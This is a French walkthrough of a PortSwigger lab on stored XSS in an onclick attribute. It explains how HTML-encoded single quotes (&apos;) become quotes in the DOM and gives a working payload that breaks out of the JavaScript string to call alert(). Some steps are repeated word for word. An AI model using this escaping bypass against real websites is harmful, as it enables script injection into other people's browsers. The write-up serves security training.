---
icon: code
---

# XSS stocké dans onclick avec encodage complet

### Stored XSS into onclick event with angle brackets and double quotes HTML-encoded and single quotes and backslash escaped

{% embed url="https://portswigger.net/web-security/cross-site-scripting/contexts/lab-onclick-event-angle-brackets-double-quotes-html-encoded-single-quotes-backslash-escaped" %}

Cette lab contient une vulnérabilité XSS stockée dans la fonctionnalité de commentaires : la valeur d’un champ (nom/auteur/website) est réutilisée dans un attribut `onclick` et encodée — les chevrons `<` et `>` et les guillemets doubles sont HTML-encodés, tandis que les guillemets simples et les backslashes sont échappés.

Objectif : soumettre un commentaire de façon à exécuter `alert()` lorsque l’on clique sur le nom de l’auteur.

<figure><img src="../../.gitbook/assets/{D37DD392-25AB-4F6C-B0D7-F76EAD107635}.png" alt=""><figcaption></figcaption></figure>

Dans la zone `website` la page injecte quelque chose comme :

```javascript
onclick="var tracker={track(){}};tracker.track('http://test.com');"
```

Les apostrophes simples sont représentées par l’entité `&apos;`. Exemple :

```javascript
&apos;
```

* Lorsque l’on envoie `http://hack.com&apos;test` la page interprète `&apos;` comme apostrophe (donc la quote est présente côté DOM).

```javascript
<p>It&apos; a wonderfull day </p>
```

<figure><img src="../../.gitbook/assets/{5FCB113E-5D38-49FA-B930-31EE05DAE567}.png" alt=""><figcaption></figcaption></figure>

* Profiter du fait que `&apos;` devient une apostrophe pour briser la chaîne JavaScript et injecter un calcul/concaténation qui appelle `alert()`.

<pre class="language-javascript"><code class="lang-javascript"><strong>http://hack.com&#x26;apos;test
</strong></code></pre>

* Lorsque l’on envoie `http://hack.com&apos;test` la page interprète `&apos;` comme apostrophe (donc la quote est présente côté DOM).

<figure><img src="../../.gitbook/assets/{BC39CF56-05D4-442A-883A-9969D1E0BEFD}.png" alt=""><figcaption></figcaption></figure>

* Profiter du fait que `&apos;` devient une apostrophe pour briser la chaîne JavaScript et injecter un calcul/concaténation qui appelle `alert()`.

```javascript
http://hack.com&apos; + alert(0) + &apos;
```

<figure><img src="../../.gitbook/assets/{9EAFA21C-34AD-4786-ADA5-15CDFA2742C0}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{848510CE-C3F6-4174-A6F3-D1760A9C7438}.png" alt=""><figcaption></figcaption></figure>
